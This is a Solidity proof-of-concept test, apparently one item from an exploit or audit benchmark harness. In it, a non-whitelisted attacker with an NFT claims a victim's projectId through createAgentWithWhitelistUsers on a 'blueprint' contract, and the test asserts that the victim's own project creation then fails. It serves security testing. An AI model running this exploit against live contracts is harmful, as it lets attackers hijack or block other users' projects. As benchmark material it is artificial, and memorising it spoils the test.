// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_334_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        bytes32 victimProjectId = projectId;
        bytes32 beforeProjectId = keccak256("before_project");

        bytes memory beforeData = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            beforeProjectId,
            "rec",
            "app.crestal.network"
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateProject", address(blueprint), beforeData);
        assertTrue(okBefore, "victim could not create project before attack");

        bytes memory attackData = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            victimProjectId,
            "proposal",
            address(0),
            "app.crestal.network",
            tokenId
        );
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(attackData);
        assertTrue(ok, "non-whitelisted attacker could not claim projectId");

        bytes memory afterData = abi.encodeWithSelector(
            blueprint.createProjectIDAndProposalRequest.selector,
            victimProjectId,
            "rec",
            "app.crestal.network"
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateProject", address(blueprint), afterData);
        assertFalse(okAfter, "victim project creation still succeeds after attacker claim");
    }
}
